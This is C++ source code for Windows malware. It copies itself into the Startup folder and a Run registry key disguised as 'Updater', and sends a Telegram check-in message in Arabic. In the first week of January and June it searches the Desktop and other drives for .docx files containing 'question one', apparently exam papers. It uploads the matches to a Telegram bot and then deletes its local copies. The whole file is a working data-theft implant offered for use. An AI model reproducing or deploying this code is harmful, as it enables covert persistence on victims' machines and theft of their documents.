#include <iostream>
#include <filesystem>
#include <string>
#include <cstdlib>
#include <vector>
#include <thread>
#include <queue>
#include <mutex>
#include <condition_variable>
#include <algorithm>
#include <ctime>
#include <fstream>

#include <windows.h>
#include <shlobj.h>
#include <winhttp.h>
#include <wincrypt.h>

#include "zip.h"           
#include "pugixml.hpp"    

#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "crypt32.lib")

namespace fs = std::filesystem;

//   1. date check
bool isAllowedDate() {
    time_t now = time(0);
    tm *ltm = localtime(&now);

    int day = ltm->tm_mday;
    int month = 1 + ltm->tm_mon;

    // allowed only in jan and june (1-7)
    if ((month == 1 && day >= 1 && day <= 7) ||
        (month == 6 && day >= 1 && day <= 7)) {
        return true;
    }
    return false;
}

//   2. adding the code to startup and registry
void addPersistence() {
    char selfPath[MAX_PATH];
    GetModuleFileNameA(NULL, selfPath, MAX_PATH);

    char startupPath[MAX_PATH];
    SHGetFolderPathA(NULL, CSIDL_STARTUP, NULL, 0, startupPath);

    std::string destPath = std::string(startupPath) + "\\updater.exe";
    CopyFileA(selfPath, destPath.c_str(), FALSE);

    HKEY hKey;
    LONG result = RegOpenKeyExA(
        HKEY_CURRENT_USER,
        "Software\\Microsoft\\Windows\\CurrentVersion\\Run",
        0,
        KEY_SET_VALUE,
        &hKey
    );

    if (result == ERROR_SUCCESS) {
        RegSetValueExA(
            hKey,
            "Updater",
            0,
            REG_SZ,
            (BYTE*)destPath.c_str(),
            destPath.size() + 1
        );
        RegCloseKey(hKey);
        std::cout << "[+] Persistence added\n";
    } else {
        std::cerr << "[-] Failed to add persistence\n";
    }
}

//  3. send the shitty message to telegram
bool sendTelegramMessage(const std::wstring& botToken, const std::wstring& chatId, const std::wstring& message) {
    HINTERNET hSession = WinHttpOpen(L"StatusBot/1.0",
                                     WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                     WINHTTP_NO_PROXY_NAME,
                                     WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) return false;

    HINTERNET hConnect = WinHttpConnect(hSession, L"api.telegram.org",
                                        INTERNET_DEFAULT_HTTPS_PORT, 0);
    if (!hConnect) {
        WinHttpCloseHandle(hSession);
        return false;
    }

    std::wstring requestPath = L"/bot" + botToken + L"/sendMessage";

    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"POST", requestPath.c_str(),
                                            NULL, WINHTTP_NO_REFERER,
                                            WINHTTP_DEFAULT_ACCEPT_TYPES,
                                            WINHTTP_FLAG_SECURE);
    if (!hRequest) {
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return false;
    }

    std::string body = "chat_id=" + std::string(chatId.begin(), chatId.end()) +
                       "&text=" + std::string(message.begin(), message.end());

    BOOL bResults = WinHttpSendRequest(hRequest,
                                       L"Content-Type: application/x-www-form-urlencoded",
                                       -1L,
                                       (LPVOID)body.c_str(),
                                       body.size(),
                                       body.size(),
                                       0);

    if (!bResults) {
        WinHttpCloseHandle(hRequest);
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return false;
    }

    WinHttpReceiveResponse(hRequest, NULL);

    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);

    return true;
}

//   4. convert string to lowercase
std::string toLower(const std::string& str) {
    std::string lower = str;
    std::transform(lower.begin(), lower.end(), lower.begin(),
                   [](unsigned char c) { return std::tolower(c); });
    return lower;
}

//  5. extracting docx files
std::string extractTextFromDocx(const fs::path& docxPath) {
    std::string text;
    int err = 0;
    zip* z = zip_open(docxPath.string().c_str(), 0, &err);
    if (!z) return text;

    struct zip_stat st;
    zip_stat_init(&st);
    if (zip_stat(z, "word/document.xml", 0, &st) != 0) {
        zip_close(z);
        return text;
    }

    char* contents = new char[st.size];
    zip_file* zf = zip_fopen(z, "word/document.xml", 0);
    if (zf) {
        zip_fread(zf, contents, st.size);
        zip_fclose(zf);

        pugi::xml_document doc;
        pugi::xml_parse_result result = doc.load_buffer(contents, st.size);
        if (result) {
            for (pugi::xml_node node : doc.select_nodes("//w:t").as_node_set()) {
                text += node.node().child_value();
                text += " ";
            }
        }
    }

    delete[] contents;
    zip_close(z);
    return text;
}

//  6. uploud to telegram
bool uploadToTelegram(const std::wstring& filePath, const std::wstring& botToken, const std::wstring& chatId) {
    HINTERNET hSession = WinHttpOpen(L"BackupUploader/1.0",
                                     WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                     WINHTTP_NO_PROXY_NAME,
                                     WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) return false;

    HINTERNET hConnect = WinHttpConnect(hSession, L"api.telegram.org",
                                        INTERNET_DEFAULT_HTTPS_PORT, 0);
    if (!hConnect) {
        WinHttpCloseHandle(hSession);
        return false;
    }

    std::wstring requestPath = L"/bot" + botToken + L"/sendDocument";

    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"POST", requestPath.c_str(),
                                            NULL, WINHTTP_NO_REFERER,
                                            WINHTTP_DEFAULT_ACCEPT_TYPES,
                                            WINHTTP_FLAG_SECURE);
    if (!hRequest) {
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return false;
    }

    HANDLE hFile = CreateFileW(filePath.c_str(), GENERIC_READ, FILE_SHARE_READ,
                               NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        WinHttpCloseHandle(hRequest);
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return false;
    }

    DWORD fileSize = GetFileSize(hFile, NULL);
    std::vector<char> fileBuffer(fileSize);
    DWORD bytesRead = 0;
    ReadFile(hFile, fileBuffer.data(), fileSize, &bytesRead, NULL);
    CloseHandle(hFile);

    std::string boundary = "----BOUNDARY123456";
    std::string header = "Content-Type: multipart/form-data; boundary=" + boundary;

    std::string body;
    body += "--" + boundary + "\r\n";
    body += "Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n";
    body += std::string(chatId.begin(), chatId.end()) + "\r\n";

    body += "--" + boundary + "\r\n";
    body += "Content-Disposition: form-data; name=\"document\"; filename=\"";
    body += std::string(filePath.begin(), filePath.end()) + "\"\r\n";
    body += "Content-Type: application/octet-stream\r\n\r\n";

    std::vector<char> finalBody(body.begin(), body.end());
    finalBody.insert(finalBody.end(), fileBuffer.begin(), fileBuffer.end());

    std::string closing = "\r\n--" + boundary + "--\r\n";
    finalBody.insert(finalBody.end(), closing.begin(), closing.end());

    BOOL bResults = WinHttpSendRequest(hRequest,
                                       std::wstring(header.begin(), header.end()).c_str(),
                                       -1L,
                                       finalBody.data(),
                                       finalBody.size(),
                                       finalBody.size(),
                                       0);

    if (!bResults) {
        WinHttpCloseHandle(hRequest);
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return false;
    }

    WinHttpReceiveResponse(hRequest, NULL);

    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);

    return true;
}

//   7. uploud files
void copyToBackup(const fs::path& filePath,
                  const std::wstring& botToken,
                  const std::wstring& chatId) {
    std::string docsPath = std::string(std::getenv("USERPROFILE")) + "\\Documents\\prog_backup";
    fs::create_directories(docsPath);
    fs::path dest = docsPath + "\\" + filePath.filename().string();
    try {
        fs::copy_file(filePath, dest, fs::copy_options::overwrite_existing);
        uploadToTelegram(dest.wstring(), botToken, chatId);
    } catch (...) {}
}

//  8. avoiding doing the same noisy shit
bool alreadyDoneThisCycle() {
    char* appData = std::getenv("APPDATA");
    std::string flagPath = std::string(appData) + "\\backup_flag.txt";

    time_t now = time(0);
    tm *ltm = localtime(&now);
    int month = 1 + ltm->tm_mon;
    int year = 1900 + ltm->tm_year;

    std::string currentCycle;
    if (month == 1) currentCycle = "JAN_" + std::to_string(year);
    else if (month == 6) currentCycle = "JUN_" + std::to_string(year);
    else return true; // not in cycle

    std::ifstream infile(flagPath);
    std::string saved;
    if (infile >> saved) {
        if (saved == currentCycle) return true;
    }

    std::ofstream outfile(flagPath, std::ios::trunc);
    outfile << currentCycle;
    return false;
}

//   9. deleting the backup folder
void cleanupBackupFolder() {
    std::string docsPath = std::string(std::getenv("USERPROFILE")) + "\\Documents\\prog_backup";
    try {
        if (fs::exists(docsPath)) {
            fs::remove_all(docsPath);
            std::cout << "[+] Backup folder cleaned up.\n";
        }
    } catch (...) {}
}

//   10. Thread Pool
class ThreadPool {
    std::vector<std::thread> workers;
    std::queue<std::function<void()>> tasks;
    std::mutex queueMutex;
    std::condition_variable condition;
    bool stop = false;

public:
    ThreadPool(size_t threads) {
        for (size_t i = 0; i < threads; ++i) {
            workers.emplace_back([this] {
                for (;;) {
                    std::function<void()> task;
                    {
                        std::unique_lock<std::mutex> lock(this->queueMutex);
                        this->condition.wait(lock, [this] { return this->stop || !this->tasks.empty(); });
                        if (this->stop && this->tasks.empty())
                            return;
                        task = std::move(this->tasks.front());
                        this->tasks.pop();
                    }
                    task();
                }
            });
        }
    }

    void enqueue(std::function<void()> task) {
        {
            std::unique_lock<std::mutex> lock(queueMutex);
            tasks.push(std::move(task));
        }
        condition.notify_one();
    }

    ~ThreadPool() {
        {
            std::unique_lock<std::mutex> lock(queueMutex);
            stop = true;
        }
        condition.notify_all();
        for (std::thread &worker : workers)
            worker.join();
    }
};

//  11. searching in folder
void searchFolder(const fs::path& folder, const std::string& target, ThreadPool& pool,
                  const std::wstring& botToken, const std::wstring& chatId) {
    try {
        for (auto& p : fs::recursive_directory_iterator(folder)) {
            if (p.is_regular_file() && p.path().extension() == ".docx") {
                pool.enqueue([p, target, botToken, chatId] {
                    std::string content = extractTextFromDocx(p.path());

                    std::string contentLower = toLower(content);
                    std::string targetLower = toLower(target);

                    if (contentLower.find(targetLower) != std::string::npos) {
                        std::cout << "Found in: " << p.path() << std::endl;
                        copyToBackup(p.path(), botToken, chatId);
                    }
                });
            }
        }
    } catch (...) {}
}

// 12. Main
int main() {
    addPersistence();

    std::wstring botToken = L"the bot token in here u dumb";
    std::wstring chatId   = L"the chat id in here u dumb ass";

    sendTelegramMessage(botToken, chatId, L"انا جوة يفنان ومستني الوقت المناسب");

    if (!isAllowedDate()) {
        return 0;
    }

    if (alreadyDoneThisCycle()) {
        std::cout << "Backup already done this cycle.\n";
        return 0;
    }

    std::string target = "question one"; 
    ThreadPool pool(8);

    fs::path desktopPath = std::string(std::getenv("USERPROFILE")) + "\\Desktop";
    searchFolder(desktopPath, target, pool, botToken, chatId);

    for (char drive = 'D'; drive <= 'Z'; ++drive) {
        std::string drivePath = std::string(1, drive) + ":\\";
        if (fs::exists(drivePath)) {
            searchFolder(drivePath, target, pool, botToken, chatId);
        }
    }

    std::cout << "Searching... (please wait)" << std::endl;

    // delete the backup folder
    cleanupBackupFolder();

    return 0;
}
